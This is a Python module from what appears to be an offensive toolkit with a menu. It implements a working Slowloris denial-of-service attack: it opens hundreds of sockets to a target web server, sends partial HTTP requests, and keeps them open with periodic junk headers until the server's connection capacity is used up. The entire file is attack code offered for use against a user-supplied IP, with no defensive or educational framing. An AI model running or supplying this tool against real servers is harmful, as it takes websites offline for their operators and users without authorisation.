# modules/slowloris.py
import socket
import threading
import time
import random
from utils.colors import *

def slowloris_attack(target_ip, target_port, sockets_count, duration):
    print(f"{GREEN}Starting Slowloris Attack on {target_ip}:{target_port}{RESET}")
    print(f"{YELLOW}Sockets: {sockets_count} | Duration: {duration}s{RESET}")
    
    def create_socket():
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(4)
        
        try:
            sock.connect((target_ip, target_port))
            sock.send(f"GET /?{random.randint(0, 9999)} HTTP/1.1\r\n".encode())
            sock.send(f"Host: {target_ip}\r\n".encode())
            sock.send("User-Agent: Mozilla/5.0\r\n".encode())
            sock.send("Accept: text/html\r\n".encode())
            sock.send("Connection: keep-alive\r\n".encode())
            sock.send("\r\n".encode())
            return sock
        except:
            return None
    
    def keep_alive(sock):
        end_time = time.time() + duration
        while time.time() < end_time:
            try:
                sock.send("X-a: {}\r\n".format(random.randint(1, 9999)).encode())
                time.sleep(10)
            except:
                break
        try:
            sock.close()
        except:
            pass
    
    socket_list = []
    
    # Create initial sockets
    for _ in range(sockets_count):
        sock = create_socket()
        if sock:
            socket_list.append(sock)
    
    # Start keep-alive threads
    thread_list = []
    for sock in socket_list:
        t = threading.Thread(target=keep_alive, args=(sock,))
        t.start()
        thread_list.append(t)
    
    for t in thread_list:
        t.join()
    
    print(f"{GREEN}Slowloris Attack completed!{RESET}")

def slowloris_menu():
    os.system('clear' if os.name == 'posix' else 'cls')
    print(f"{CYAN}╔════════════════════════════════════════╗")
    print(f"║         {WHITE}Slowloris Attack Options{CYAN}      ║")
    print(f"╚════════════════════════════════════════╝")
    
    sockets = int(input(f"{YELLOW}Number of sockets (default 500): {RESET}") or "500")
    duration = int(input(f"{YELLOW}Duration in seconds (default 300): {RESET}") or "300")
    
    slowloris_attack(Config.target_ip, Config.target_port, sockets, duration)